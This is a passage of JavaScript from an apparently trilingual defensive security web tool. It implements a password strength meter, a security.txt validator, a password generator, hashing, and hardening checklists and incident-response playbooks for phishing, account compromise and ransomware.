  var lower=pw.toLowerCase();
  if(COMMON_PW.some(function(w){return lower.indexOf(w)>-1;})){ entropy*=0.35; feedback.push(L3("تحتوي على كلمة/نمط شائع جداً يخمّنه المهاجمون أولاً.","Contains a very common word/pattern attackers guess first.","Bevat een zeer veelvoorkomend woord/patroon dat aanvallers eerst raden.")); }
  if(/(.)\1{2,}/.test(pw)){ entropy-=8; feedback.push(L3("فيها أحرف مكررة متتالية.","Has repeated consecutive characters.","Heeft herhaalde opeenvolgende tekens.")); }
  if(/(012|123|234|345|456|567|678|789|abc|bcd|qwe|asd)/i.test(pw)){ entropy-=8; feedback.push(L3("فيها تسلسل متوقع (123 / abc / qwe).","Contains a predictable sequence (123 / abc / qwe).","Bevat een voorspelbare reeks (123 / abc / qwe).")); }
  if(/(19|20)\d{2}/.test(pw)){ entropy-=6; feedback.push(L3("فيها سنة — سهلة التخمين من بياناتك العامة.","Contains a year — easy to guess from public info.","Bevat een jaar — makkelijk te raden uit openbare info.")); }
  if(pw.length<12) feedback.push(L3("اجعلها 16 حرفاً فأكثر؛ الطول أهم من التعقيد.","Make it 16+ characters; length beats complexity.","Maak het 16+ tekens; lengte wint van complexiteit."));
  if(pool<60) feedback.push(L3("نوّع الأحرف: كبيرة وصغيرة وأرقام ورموز — أو استخدم عبارة مرور طويلة.","Mix cases, digits, and symbols — or use a long passphrase.","Mix hoofd-/kleine letters, cijfers en symbolen — of gebruik een lange wachtwoordzin."));
  entropy=Math.max(0,Math.round(entropy));
  var score=Math.max(0,Math.min(100,Math.round(entropy/1.1)));
  return {entropy:entropy,score:score,feedback:feedback};
}
function renderPassword(){
  var pw=document.getElementById("pwInput").value;
  var box=document.getElementById("pwResult");
  var r=passwordStrength(pw);
  if(!r){ box.innerHTML=""; return; }
  var sev=r.score>=75?"LOW":r.score>=50?"MEDIUM":r.score>=30?"HIGH":"CRITICAL";
  var label=r.score>=75?L3("قوية","Strong","Sterk"):r.score>=50?L3("متوسطة","Fair","Redelijk"):r.score>=30?L3("ضعيفة","Weak","Zwak"):L3("ضعيفة جداً","Very weak","Zeer zwak");
  box.innerHTML='<div class="meter" aria-hidden="true"><i style="width:'+r.score+'%"></i></div>'
    +'<div class="progress-line"><span><b>'+esc(label)+'</b> · '+r.score+'/100</span>'
    +'<span>'+esc(T("pwEntropy"))+': ~'+r.entropy+' '+esc(T("pwBits"))+'</span></div>'
    +(r.feedback.length?'<ul style="color:var(--muted);margin:10px 0 0;padding-inline-start:20px">'+r.feedback.map(function(f){return "<li>"+esc(f)+"</li>";}).join("")+'</ul>':"");
  RESULTS.password={score:r.score,entropyBits:r.entropy,strength:label};
}

/* ================= security.txt ================= */
var ST_SAMPLE="Contact: mailto:security@example.com\nExpires: 2027-06-01T00:00:00.000Z\nEncryption: https://example.com/pgp-key.txt\nPreferred-Languages: ar, en, nl\nCanonical: https://example.com/.well-known/security.txt\nPolicy: https://example.com/security-policy";
function runSectxtValidate(){
  var text=document.getElementById("stInput").value.trim();
  var empty=document.getElementById("stEmpty"), box=document.getElementById("stResult");
  if(!text){ empty.hidden=false; box.hidden=true; return; }
  empty.hidden=true;
  var fields={};
  text.split(/\r?\n/).forEach(function(line){
    var m=line.match(/^\s*([A-Za-z-]+)\s*:\s*(.+)$/);
    if(m){ var k=m[1].toLowerCase(); (fields[k]=fields[k]||[]).push(m[2].trim()); }
  });
  var findings=[], score=0;
  if(fields.contact){ score+=35; findings.push({level:"green",title:"Contact ✓",desc:fields.contact.join(", ")}); }
  else findings.push({level:"red",title:L3("حقل Contact مفقود (إلزامي)","Contact field missing (required)","Contact-veld ontbreekt (verplicht)"),desc:L3("أضف Contact: mailto: أو رابط نموذج إبلاغ.","Add Contact: mailto: or a reporting-form URL.","Voeg Contact: mailto: of een meldformulier-URL toe.")});
  if(fields.expires){
    var exp=new Date(fields.expires[0]), now=new Date();
    if(isNaN(exp.getTime())){ findings.push({level:"red",title:L3("تاريخ Expires غير صالح","Invalid Expires date","Ongeldige Expires-datum"),desc:fields.expires[0]}); }
    else if(exp<now){ findings.push({level:"red",title:L3("الملف منتهي الصلاحية","File has expired","Bestand is verlopen"),desc:fields.expires[0]}); }
    else{
      score+=35;
      var days=Math.round((exp-now)/86400000);
      if(days>365){ findings.push({level:"amber",title:L3("تاريخ الانتهاء أبعد من سنة","Expiry more than one year ahead","Verloop meer dan een jaar vooruit"),desc:L3("RFC 9116 ينصح بأقل من سنة لضمان مراجعة دورية.","RFC 9116 recommends under one year to force periodic review.","RFC 9116 raadt minder dan een jaar aan voor periodieke controle.")}); }
      else findings.push({level:"green",title:"Expires ✓",desc:fields.expires[0]+" ("+days+" "+L3("يوماً متبقياً","days left","dagen over")+")"});
      if(days<=30) findings.push({level:"amber",title:L3("ينتهي قريباً — جدّده الآن","Expiring soon — renew now","Verloopt binnenkort — vernieuw nu"),desc:""});
    }
  } else findings.push({level:"red",title:L3("حقل Expires مفقود (إلزامي)","Expires field missing (required)","Expires-veld ontbreekt (verplicht)"),desc:L3("أضف تاريخ انتهاء بصيغة ISO 8601 خلال سنة.","Add an ISO 8601 expiry date within one year.","Voeg een ISO 8601-verloopdatum binnen een jaar toe.")});
  [["encryption","Encryption"],["preferred-languages","Preferred-Languages"],["canonical","Canonical"],["policy","Policy"],["acknowledgments","Acknowledgments"]].forEach(function(f){
    if(fields[f[0]]){ score+=6; findings.push({level:"green",title:f[1]+" ✓",desc:fields[f[0]].join(", ")}); }
    else findings.push({level:"blue",title:f[1]+" — "+L3("اختياري، غير موجود","optional, not present","optioneel, niet aanwezig"),desc:""});
  });
  score=Math.min(100,score);
  var grade=score>=90?"A":score>=75?"B":score>=60?"C":score>=40?"D":"F";
  var sev=score>=75?"LOW":score>=50?"MEDIUM":score>=25?"HIGH":"CRITICAL";
  box.innerHTML='<div class="score-head">'+ringHTML(score,sevColor(sev))
    +'<div><span class="sev '+sev.toLowerCase()+'">'+esc(T("hdGrade"))+': '+grade+'</span>'
    +'<p class="verdict">'+esc(L3("وفق RFC 9116","Per RFC 9116","Volgens RFC 9116"))+'</p></div></div>'
    +findingsHTML(findings);
  box.hidden=false;
  RESULTS.sectxt={score:score,grade:grade,findings:findings.map(function(f){return f.title;})};
}
function sectxtGenerated(){
  var lines=[];
  var c=document.getElementById("stContact").value.trim();
  var e=document.getElementById("stExpires").value;
  var enc=document.getElementById("stEncryption").value.trim();
  var langs=document.getElementById("stLangs").value.trim();
  var can=document.getElementById("stCanonical").value.trim();
  var pol=document.getElementById("stPolicy").value.trim();
  var ack=document.getElementById("stAck").value.trim();
  if(c) lines.push("Contact: "+c);
  if(e) lines.push("Expires: "+e+"T00:00:00.000Z");
  if(enc) lines.push("Encryption: "+enc);
  if(langs) lines.push("Preferred-Languages: "+langs);
  if(can) lines.push("Canonical: "+can);
  if(pol) lines.push("Policy: "+pol);
  if(ack) lines.push("Acknowledgments: "+ack);
  return lines.join("\n");
}
function refreshSectxtPreview(){
  var txt=sectxtGenerated();
  document.getElementById("stPreview").textContent=txt||L3("املأ الحقول لترى المعاينة…","Fill in the fields to see the preview…","Vul de velden in om het voorbeeld te zien…");
}
function downloadFile(name,content,type){
  var blob=new Blob([content],{type:type||"text/plain;charset=utf-8"});
  var a=document.createElement("a"); a.href=URL.createObjectURL(blob); a.download=name;
  document.body.appendChild(a); a.click();
  setTimeout(function(){ URL.revokeObjectURL(a.href); a.remove(); },400);
}

/* ================= Toolkit: generator & hash ================= */
function secureRandomInt(max){
  var arr=new Uint32Array(1), limit=Math.floor(4294967296/max)*max, v;
  do{ crypto.getRandomValues(arr); v=arr[0]; }while(v>=limit);
  return v%max;
}
function generatePassword(){
  var len=parseInt(document.getElementById("genLen").value,10)||20;
  var sets=[];
  if(document.getElementById("genLower").checked) sets.push("abcdefghijkmnopqrstuvwxyz");
  if(document.getElementById("genUpper").checked) sets.push("ABCDEFGHJKLMNPQRSTUVWXYZ");
  if(document.getElementById("genDigits").checked) sets.push("23456789");
  if(document.getElementById("genSymbols").checked) sets.push("!@#$%^&*()-_=+[]{}<>?");
  if(!sets.length){ sets.push("abcdefghijkmnopqrstuvwxyz"); document.getElementById("genLower").checked=true; }
  var all=sets.join(""), chars=[];
  sets.forEach(function(s){ chars.push(s[secureRandomInt(s.length)]); });
  while(chars.length<len) chars.push(all[secureRandomInt(all.length)]);
  for(var i=chars.length-1;i>0;i--){ var j=secureRandomInt(i+1); var t=chars[i]; chars[i]=chars[j]; chars[j]=t; }
  var pw=chars.join("");
  document.getElementById("genOut").value=pw;
  var ent=Math.round(len*Math.log2(all.length));
  document.getElementById("genEntropy").textContent=T("pwEntropy")+": ~"+ent+" "+T("pwBits");
  RESULTS.generator={length:len,entropyBits:ent};
}
function hexOf(buf){
  return Array.prototype.map.call(new Uint8Array(buf),function(b){return b.toString(16).padStart(2,"0");}).join("");
}
function runHash(){
  var text=document.getElementById("hashInput").value;
  var empty=document.getElementById("hashEmpty"), box=document.getElementById("hashResult");
  if(!text){ empty.hidden=false; box.innerHTML=""; return; }
  empty.hidden=true;
  if(!crypto.subtle){
    box.innerHTML='<p class="empty-msg">'+esc(L3("WebCrypto غير متاح في هذا السياق (يلزم HTTPS).","WebCrypto is unavailable in this context (HTTPS required).","WebCrypto is niet beschikbaar in deze context (HTTPS vereist)."))+'</p>';
    return;
  }
  var data=new TextEncoder().encode(text);
  var algos=["SHA-256","SHA-384","SHA-512"], out={};
  Promise.all(algos.map(function(a){
    return crypto.subtle.digest(a,data).then(function(buf){ out[a]=hexOf(buf); });
  })).then(function(){
    box.innerHTML=algos.map(function(a){
      return '<div class="hash-out"><div class="hv"><b>'+a+'</b><pre class="code">'+out[a]+'</pre></div>'
        +'<button type="button" class="btn small" data-copy-hash="'+a+'">'+esc(T("copy"))+'</button></div>';
    }).join("");
    box.querySelectorAll("[data-copy-hash]").forEach(function(b){
      b.addEventListener("click",function(){ copyText(out[b.getAttribute("data-copy-hash")]); });
    });
    RESULTS.hash=out;
  });
}

/* ================= Hardening checklist ================= */
var CHECKLIST=[
 {cat:{ar:"الحسابات",en:"Accounts",nl:"Accounts"},items:[
  {id:"mfa-email",ar:["المصادقة الثنائية على البريد الرئيسي","بريدك مفتاح استرداد كل حساباتك — احمِه أولاً."],en:["MFA on your main email","Your email is the recovery key to everything — protect it first."],nl:["MFA op je hoofde-mail","Je e-mail is de herstelsleutel tot alles — bescherm die eerst."]},
  {id:"pw-manager",ar:["مدير كلمات مرور + كلمات فريدة","لا إعادة استخدام لأي كلمة مرور."],en:["Password manager + unique passwords","No password is ever reused."],nl:["Wachtwoordmanager + unieke wachtwoorden","Geen enkel wachtwoord wordt hergebruikt."]},
  {id:"mfa-bank",ar:["المصادقة الثنائية على البنوك والمال","ومفاتيح مرور حيثما توفرت."],en:["MFA on banking & finance","Passkeys wherever available."],nl:["MFA op bank- & financiële accounts","Passkeys waar beschikbaar."]},
  {id:"recovery",ar:["رموز استرداد محفوظة دون اتصال","وعناوين/أرقام استرداد محدّثة."],en:["Recovery codes stored offline","Recovery addresses/numbers up to date."],nl:["Herstelcodes offline bewaard","Hersteladressen/-nummers actueel."]},
  {id:"sessions",ar:["مراجعة الجلسات والأجهزة المرتبطة","وإلغاء ما لا تعرفه."],en:["Reviewed sessions & linked devices","Revoked anything unrecognized."],nl:["Sessies & gekoppelde apparaten gecontroleerd","Onbekende toegang ingetrokken."]}]},
 {cat:{ar:"الأجهزة",en:"Devices",nl:"Apparaten"},items:[
  {id:"updates",ar:["تحديثات تلقائية مفعّلة","نظام التشغيل والمتصفح والتطبيقات."],en:["Automatic updates enabled","OS, browser, and apps."],nl:["Automatische updates ingeschakeld","OS, browser en apps."]},
  {id:"disk-enc",ar:["تشفير القرص مفعّل","BitLocker أو FileVault أو LUKS."],en:["Disk encryption on","BitLocker, FileVault, or LUKS."],nl:["Schijfversleuteling aan","BitLocker, FileVault of LUKS."]},
  {id:"screen-lock",ar:["قفل شاشة تلقائي سريع","مع بصمة/وجه أو PIN قوي."],en:["Fast automatic screen lock","With biometrics or a strong PIN."],nl:["Snelle automatische schermvergrendeling","Met biometrie of sterke pincode."]},
  {id:"antimalware",ar:["حماية من البرمجيات الخبيثة محدّثة","ومراجعة الإضافات والتطبيقات المثبتة."],en:["Up-to-date anti-malware","Reviewed installed apps & extensions."],nl:["Actuele anti-malware","Geïnstalleerde apps & extensies gecontroleerd."]},
  {id:"find-device",ar:["تتبع الجهاز وقفله عن بُعد مفعّل","للهاتف والحاسوب المحمول."],en:["Find/lock device remotely enabled","For phone and laptop."],nl:["Apparaat op afstand vinden/vergrendelen aan","Voor telefoon en laptop."]}]},
 {cat:{ar:"الشبكة",en:"Network",nl:"Netwerk"},items:[
  {id:"router-pw",ar:["كلمة مرور مسؤول الراوتر مغيّرة","والإدارة عن بُعد معطّلة."],en:["Router admin password changed","Remote management disabled."],nl:["Router-adminwachtwoord gewijzigd","Beheer op afstand uitgeschakeld."]},
  {id:"wpa3",ar:["WPA3 أو WPA2-AES فقط","وWPS معطّل."],en:["WPA3 or WPA2-AES only","WPS disabled."],nl:["Alleen WPA3 of WPA2-AES","WPS uitgeschakeld."]},
  {id:"firmware",ar:["برنامج الراوتر الثابت محدّث","ومراجعة الأجهزة المتصلة."],en:["Router firmware updated","Connected devices reviewed."],nl:["Routerfirmware bijgewerkt","Verbonden apparaten gecontroleerd."]},
  {id:"guest",ar:["شبكة ضيوف للزوار وأجهزة IoT","مع عزل العملاء."],en:["Guest network for visitors & IoT","With client isolation."],nl:["Gastnetwerk voor bezoekers & IoT","Met client-isolatie."]},
  {id:"vpn-public",ar:["حذر على شبكات Wi-Fi العامة","تجنّب البنوك عليها أو استخدم VPN موثوقاً."],en:["Careful on public Wi-Fi","Avoid banking there or use a trusted VPN."],nl:["Voorzichtig op openbare wifi","Vermijd bankzaken daar of gebruik een vertrouwde VPN."]}]},
 {cat:{ar:"النسخ الاحتياطي",en:"Backups",nl:"Back-ups"},items:[
  {id:"backup-321",ar:["نسخ احتياطي بقاعدة 3-2-1","ثلاث نسخ، وسيطان، واحدة خارج الموقع."],en:["3-2-1 backups","Three copies, two media, one off-site."],nl:["3-2-1 back-ups","Drie kopieën, twee media, één off-site."]},
  {id:"backup-offline",ar:["نسخة مفصولة أو غير قابلة للتعديل","حماية من برمجيات الفدية."],en:["One offline/immutable copy","Ransomware protection."],nl:["Eén offline/immutable kopie","Bescherming tegen ransomware."]},
  {id:"backup-test",ar:["اختبرت الاستعادة فعلياً","خلال الأشهر الأخيرة."],en:["Restore actually tested","Within the last few months."],nl:["Herstel echt getest","In de afgelopen maanden."]},
  {id:"backup-auto",ar:["نسخ تلقائي مجدول","للهاتف والحاسوب والملفات المهمة."],en:["Automatic scheduled backups","Phone, computer, important files."],nl:["Automatische geplande back-ups","Telefoon, computer, belangrijke bestanden."]}]}
];
var checklistState={};
function renderChecklist(){
  var body=document.getElementById("clBody"), total=0, done=0;
  body.innerHTML=CHECKLIST.map(function(group){
    return '<h4 style="margin:20px 0 4px">'+esc(group.cat[LANG]||group.cat.en)+'</h4><div class="check-list">'
     +group.items.map(function(it){
        total++; var checked=!!checklistState[it.id]; if(checked) done++;
        var loc=it[LANG]||it.en;
        return '<label class="check-item'+(checked?" done":"")+'"><input type="checkbox" data-check="'+it.id+'" aria-label="'+esc(loc[0])+'"'+(checked?" checked":"")+'>'
         +'<span class="ct"><b>'+esc(loc[0])+'</b><span>'+esc(loc[1])+'</span></span></label>';
      }).join("")+'</div>';
  }).join("");
  var pct=total?Math.round(done/total*100):0;
  document.getElementById("clRing").innerHTML=ringHTML(pct,"#2dd4bf");
  document.getElementById("clCount").textContent=T("clDone")+" "+done+" "+T("clOf")+" "+total;
  document.getElementById("clMsg").textContent=pct>=100?T("clMsg100"):pct>=90?T("clMsg90"):pct>=50?T("clMsg50"):T("clMsg0");
  body.querySelectorAll("[data-check]").forEach(function(cb){
    cb.addEventListener("change",function(){ checklistState[cb.getAttribute("data-check")]=cb.checked; renderChecklist(); });
  });
  RESULTS.checklist={done:done,total:total,percent:pct};
}

/* ================= Incident playbook ================= */
var PLAYBOOK={
 phishing:{label:{ar:"نقرت رابط تصيّد",en:"Clicked a phishing link",nl:"Op phishinglink geklikt"},steps:[
  {ar:["افصل الجهاز عن الشبكة","أوقف Wi-Fi أو افصل الكابل فوراً لمنع أي اتصال إضافي."],en:["Disconnect from the network","Turn off Wi-Fi or unplug the cable at once."],nl:["Koppel los van het netwerk","Zet wifi uit of trek direct de kabel eruit."]},
  {ar:["لا تُدخل أي بيانات إضافية","وإن أدخلت كلمة مرور، اعتبرها مكشوفة."],en:["Enter no further data","If you entered a password, treat it as exposed."],nl:["Voer geen verdere gegevens in","Heb je een wachtwoord ingevoerd, beschouw het als blootgesteld."]},
  {ar:["غيّر كلمة المرور من جهاز نظيف","ابدأ بالحساب المعني ثم البريد الرئيسي."],en:["Change the password from a clean device","The affected account first, then main email."],nl:["Wijzig het wachtwoord vanaf een schoon apparaat","Eerst het getroffen account, dan hoofde-mail."]},
  {ar:["فعّل المصادقة الثنائية وألغِ الجلسات","في كل حساب مهم."],en:["Enable MFA and revoke sessions","On every important account."],nl:["Schakel MFA in en trek sessies in","Op elk belangrijk account."]},
  {ar:["افحص الجهاز من البرمجيات الخبيثة","فحص كامل بأداة موثوقة محدّثة."],en:["Scan the device for malware","Full scan with a trusted, updated tool."],nl:["Scan het apparaat op malware","Volledige scan met een vertrouwde, actuele tool."]},
  {ar:["راقب الحسابات والبنك لأسابيع","فعّل تنبيهات تسجيل الدخول والمعاملات."],en:["Monitor accounts & bank for weeks","Enable login and transaction alerts."],nl:["Monitor accounts & bank wekenlang","Schakel inlog- en transactiemeldingen in."]},
  {ar:["أبلغ عن الرسالة واحذفها","وفي العمل: أخبر فريق الأمن فوراً."],en:["Report and delete the message","At work: tell the security team immediately."],nl:["Meld en verwijder het bericht","Op het werk: vertel het direct aan het securityteam."]}]},
 compromised:{label:{ar:"حساب مخترق",en:"Account compromised",nl:"Account gecompromitteerd"},steps:[
  {ar:["غيّر كلمة المرور من جهاز نظيف","عبارة طويلة فريدة لم تُستخدم من قبل."],en:["Change password from a clean device","A long, unique passphrase never used before."],nl:["Wijzig wachtwoord vanaf schoon apparaat","Een lange, unieke, nooit gebruikte wachtwoordzin."]},
  {ar:["فعّل المصادقة الثنائية","فضّل مفاتيح المرور أو تطبيق مصادقة."],en:["Enable MFA","Prefer passkeys or an authenticator app."],nl:["Schakel MFA in","Geef voorkeur aan passkeys of authenticator-app."]},
  {ar:["ألغِ كل الجلسات والأجهزة الأخرى","من إعدادات أمان الحساب."],en:["Revoke all other sessions & devices","From the account security settings."],nl:["Trek alle andere sessies & apparaten in","Via de beveiligingsinstellingen van het account."]},
  {ar:["راجع قواعد تحويل البريد والاسترداد","المهاجمون يغيّرونها للبقاء داخل الحساب."],en:["Check mail forwarding & recovery settings","Attackers change them to stay inside."],nl:["Controleer doorstuur- & herstelinstellingen","Aanvallers wijzigen die om binnen te blijven."]},
  {ar:["راجع نشاط الحساب","رسائل مرسلة، مشتريات، تغييرات إعدادات."],en:["Review account activity","Sent mail, purchases, settings changes."],nl:["Controleer accountactiviteit","Verzonden mail, aankopen, instellingswijzigingen."]},
  {ar:["غيّر كلمات مرور الحسابات المشابهة","أي حساب شارك كلمة المرور نفسها."],en:["Change passwords on similar accounts","Any account that shared the same password."],nl:["Wijzig wachtwoorden van vergelijkbare accounts","Elk account met hetzelfde wachtwoord."]},
  {ar:["حذّر جهات اتصالك","إن أُرسلت رسائل احتيالية باسمك."],en:["Warn your contacts","If scam messages were sent in your name."],nl:["Waarschuw je contacten","Als er scam-berichten in jouw naam zijn verstuurd."]}]},
 ransomware:{label:{ar:"اشتباه برمجية فدية",en:"Ransomware suspicion",nl:"Ransomware-verdenking"},steps:[
  {ar:["افصل الشبكة فوراً","Wi-Fi والكابل — لمنع الانتشار والتشفير الإضافي."],en:["Disconnect the network immediately","Wi-Fi and cable — to stop spread and further encryption."],nl:["Koppel het netwerk direct los","Wifi en kabel — om verspreiding en verdere encryptie te stoppen."]},
  {ar:["لا تطفئ الجهاز إن أمكن","الحفاظ على الأدلة ومفاتيح محتملة في الذاكرة."],en:["Avoid powering off if possible","Preserves evidence and possible keys in memory."],nl:["Zet het apparaat zo mogelijk niet uit","Bewaar bewijs en mogelijke sleutels in het geheugen."]},
  {ar:["وثّق رسالة الفدية","صوّرها بهاتفك وسجّل الوقت والامتدادات المتأثرة."],en:["Document the ransom note","Photograph it and note time and affected extensions."],nl:["Documenteer de losgeldnotitie","Fotografeer deze en noteer tijd en getroffen extensies."]},
  {ar:["لا تدفع الفدية","الدفع لا يضمن الاستعادة ويموّل المجرمين."],en:["Do not pay the ransom","Payment guarantees nothing and funds criminals."],nl:["Betaal het losgeld niet","Betalen garandeert niets en financiert criminelen."]},
  {ar:["أبلغ الشرطة وفريق الأمن","وفي الاتحاد الأوروبي قد يلزم إبلاغ GDPR خلال 72 ساعة."],en:["Report to police & security team","In the EU, GDPR reporting may be due within 72 hours."],nl:["Meld bij politie & securityteam","In de EU kan AVG-melding binnen 72 uur vereist zijn."]},
  {ar:["حدّد نقطة بداية الإصابة","آخر نسخة نظيفة قبل التشفير هي أساس الاستعادة."],en:["Identify when infection started","The last clean backup before encryption is your restore base."],nl:["Bepaal wanneer de infectie begon","De laatste schone back-up vóór encryptie is je herstelbasis."]},
  {ar:["أعد البناء من نسخة نظيفة","ثبّت النظام من الصفر ثم استعد البيانات وغيّر كل كلمات المرور."],en:["Rebuild from a clean backup","Reinstall the OS, restore data, and rotate all passwords."],nl:["Herbouw vanaf een schone back-up","Herinstalleer het OS, herstel data en roteer alle wachtwoorden."]}]}
};
var playbookState={scenario:"phishing",done:{}};
function renderPlaybook(){
  var seg=document.getElementById("pbSeg");
  seg.innerHTML=Object.keys(PLAYBOOK).map(function(id){
    return '<button type="button" data-scenario="'+id+'" aria-pressed="'+(playbookState.scenario===id?"true":"false")+'">'+esc(PLAYBOOK[id].label[LANG]||PLAYBOOK[id].label.en)+'</button>';
  }).join("");
  seg.querySelectorAll("[data-scenario]").forEach(function(b){
    b.addEventListener("click",function(){ playbookState.scenario=b.getAttribute("data-scenario"); renderPlaybook(); });
  });
  var steps=PLAYBOOK[playbookState.scenario].steps, done=0;
  document.getElementById("pbSteps").innerHTML=steps.map(function(s,i){
    var key=playbookState.scenario+":"+i, checked=!!playbookState.done[key]; if(checked) done++;
    var loc=s[LANG]||s.en;
    return '<label class="check-item'+(checked?" done":"")+'"><span class="step-num">'+(i+1)+'</span>'
     +'<input type="checkbox" data-step="'+key+'" aria-label="'+esc(loc[0])+'"'+(checked?" checked":"")+'>'
     +'<span class="ct"><b>'+esc(loc[0])+'</b><span>'+esc(loc[1])+'</span></span></label>';
  }).join("");
  var pct=steps.length?Math.round(done/steps.length*100):0;
  document.getElementById("pbMeter").style.width=pct+"%";
  document.getElementById("pbCount").textContent=T("clDone")+" "+done+" "+T("clOf")+" "+steps.length;
  document.getElementById("pbPct").textContent=pct+"%";
  document.querySelectorAll("[data-step]").forEach(function(cb){
    cb.addEventListener("change",function(){ playbookState.done[cb.getAttribute("data-step")]=cb.checked; renderPlaybook(); });
  });
  RESULTS.playbook={scenario:playbookState.scenario,done:done,total:steps.length,percent:pct};
}

/* ================= Guides ================= */
var GUIDES=[
 {icon:"🔑",ar:["كلمات المرور والمصادقة الثنائية",["عبارة مرور 16+ حرفاً فريدة لكل حساب في مدير كلمات مرور.","المصادقة الثنائية في كل مكان؛ مفاتيح المرور أولاً، ثم تطبيق مصادقة، وSMS أخيراً.","رموز الاسترداد محفوظة دون اتصال."]],
  en:["Passwords & MFA",["A unique 16+ character passphrase per account in a password manager.","MFA everywhere; passkeys first, authenticator app next, SMS last.","Recovery codes stored offline."]],
  nl:["Wachtwoorden & MFA",["Een unieke wachtwoordzin van 16+ tekens per account in een wachtwoordmanager.","MFA overal; passkeys eerst, dan authenticator-app, sms als laatste.","Herstelcodes offline bewaard."]]},
 {icon:"🎣",ar:["كشف التصيّد",["افحص نطاق المرسل والرابط حرفاً بحرف قبل النقر.","الاستعجال والتهديد وطلب الرموز = علامات خطر.","تحقق عبر قناة مستقلة، وأبلغ ثم احذف."]],
  en:["Spotting phishing",["Check sender domain and URL character by character before clicking.","Urgency, threats, and code requests are red flags.","Verify via an independent channel, report, then delete."]],
  nl:["Phishing herkennen",["Controleer afzenderdomein en URL teken voor teken vóór je klikt.","Urgentie, dreiging en codeverzoeken zijn rode vlaggen.","Verifieer via een onafhankelijk kanaal, meld en verwijder."]]},
 {icon:"📶",ar:["الواي فاي والراوتر",["WPA3 أو WPA2-AES، وWPS معطّل.","كلمة مرور مسؤول جديدة وبرنامج ثابت محدّث.","شبكة ضيوف منفصلة للزوار وأجهزة IoT."]],
  en:["Wi-Fi & router",["WPA3 or WPA2-AES, WPS off.","New admin password and updated firmware.","Separate guest network for visitors and IoT."]],
  nl:["Wifi & router",["WPA3 of WPA2-AES, WPS uit.","Nieuw admin-wachtwoord en bijgewerkte firmware.","Apart gastnetwerk voor bezoekers en IoT."]]},
 {icon:"💾",ar:["النسخ الاحتياطي 3-2-1",["ثلاث نسخ، وسيطان، واحدة خارج الموقع أو مفصولة.","نسخة غير قابلة للتعديل ضد الفدية.","اختبر الاستعادة كل بضعة أشهر."]],
  en:["3-2-1 backups",["Three copies, two media, one off-site or offline.","One immutable copy against ransomware.","Test restores every few months."]],
  nl:["3-2-1 back-ups",["Drie kopieën, twee media, één off-site of offline.","Eén immutable kopie tegen ransomware.","Test herstel om de paar maanden."]]},
 {icon:"📱",ar:["تحصين الهاتف",["تحديثات تلقائية وقفل بيومتري سريع.","تطبيقات من المتجر الرسمي فقط، وراجع الصلاحيات.","تتبع الجهاز وقفله عن بُعد مفعّلان."]],
  en:["Phone hardening",["Automatic updates and fast biometric lock.","Apps only from official stores; review permissions.","Find/lock device remotely enabled."]],
  nl:["Telefoon-hardening",["Automatische updates en snelle biometrische vergrendeling.","Apps alleen uit officiële stores; controleer machtigingen.","Apparaat op afstand vinden/vergrendelen aan."]]},
 {icon:"🌐",ar:["المتصفح والخصوصية",["حظر تتبع الطرف الثالث ووضع HTTPS-Only.","إضافات قليلة وموثوقة فقط.","ملفات متصفح منفصلة للبنوك والتصفح العام."]],
  en:["Browser & privacy",["Block third-party tracking; HTTPS-Only mode.","Few, trusted extensions only.","Separate browser profiles for banking and general web."]],
  nl:["Browser & privacy",["Blokkeer tracking van derden; HTTPS-Only-modus.","Alleen weinig, vertrouwde extensies.","Aparte browserprofielen voor bank en algemeen web."]]},
 {icon:"🧑‍💻",ar:["البرمجة الآمنة",["تحقق من المدخلات، استعلامات مُعامَلة، ترميز المخرجات.","أسرار خارج الكود، وكلمات مرور بـ Argon2id/bcrypt.","ترويسات أمان وتحديث التبعيات باستمرار."]],
  en:["Secure coding",["Validate input, parameterized queries, encode output.","Secrets out of code; passwords with Argon2id/bcrypt.","Security headers and constantly updated dependencies."]],
  nl:["Veilig programmeren",["Valideer invoer, geparametriseerde queries, encodeer output.","Secrets uit code; wachtwoorden met Argon2id/bcrypt.","Security-headers en voortdurend bijgewerkte dependencies."]]},
 {icon:"🚨",ar:["عند وقوع حادث",["احتوِ أولاً: افصل الشبكة وغيّر كلمات المرور من جهاز نظيف.","وثّق كل شيء وأبلغ الجهات المعنية.","راقب الحسابات والبنك لأسابيع."]],
  en:["When an incident happens",["Contain first: disconnect and rotate passwords from a clean device.","Document everything and notify the right parties.","Monitor accounts and bank for weeks."]],
  nl:["Als er een incident gebeurt",["Beperk eerst: koppel los en roteer wachtwoorden vanaf een schoon apparaat.","Documenteer alles en meld bij de juiste partijen.","Monitor accounts en bank wekenlang."]]}
];
function renderGuides(){
  document.getElementById("gdBody").innerHTML=GUIDES.map(function(g){
    var loc=g[LANG]||g.en;
    return '<details class="guide"><summary><span aria-hidden="true">'+g.icon+'</span>'+esc(loc[0])+'</summary>'
     +'<div class="g-body"><ul>'+loc[1].map(function(b){return "<li>"+esc(b)+"</li>";}).join("")+'</ul></div></details>';
  }).join("");
}

/* ================= Export ================= */
function exportData(){
  return {tool:"CyberShield AI",exportedAt:new Date().toISOString(),language:LANG,results:RESULTS};
}
function doExport(kind){
  if(!Object.keys(RESULTS).length){ toast(T("exportEmpty")); return; }
  if(kind==="json"){
    downloadFile("cybershield-results.json",JSON.stringify(exportData(),null,2),"application/json");
  }else{
    var md="# CyberShield AI — "+L3("نتائج الفحص","Scan results","Scanresultaten")+"\n\n"
      +L3("تاريخ التصدير","Exported","Geëxporteerd")+": "+new Date().toISOString()+"\n\n";
    Object.keys(RESULTS).forEach(function(k){
      var r=RESULTS[k];
      md+="## "+k+"\n\n";
      Object.keys(r).forEach(function(f){
        if(Array.isArray(r[f])){ md+="- **"+f+"**:\n"+r[f].map(function(x){return "  - "+x;}).join("\n")+"\n"; }
        else if(typeof r[f]==="object"){ md+="- **"+f+"**:\n"+Object.keys(r[f]).map(function(a){return "  - "+a+": `"+r[f][a]+"`";}).join("\n")+"\n"; }
        else md+="- **"+f+"**: "+r[f]+"\n";
      });
      md+="\n";
    });
    md+="---\n"+T("footNote")+"\n";
    downloadFile("cybershield-results.md",md,"text/markdown;charset=utf-8");
  }
  toast(T("exportDone"));
}

/* ================= Wiring ================= */
function wire(id,event,fn){ var el=document.getElementById(id); if(el) el.addEventListener(event,fn); }
function setVal(id,v){ document.getElementById(id).value=v; }
function initTools(){
  wire("phAnalyze","click",runPhishing);
  wire("phSampleBad","click",function(){ setVal("phInput",PH_SAMPLE_BAD); runPhishing(); });
  wire("phSampleGood","click",function(){ setVal("phInput",PH_SAMPLE_GOOD); runPhishing(); });
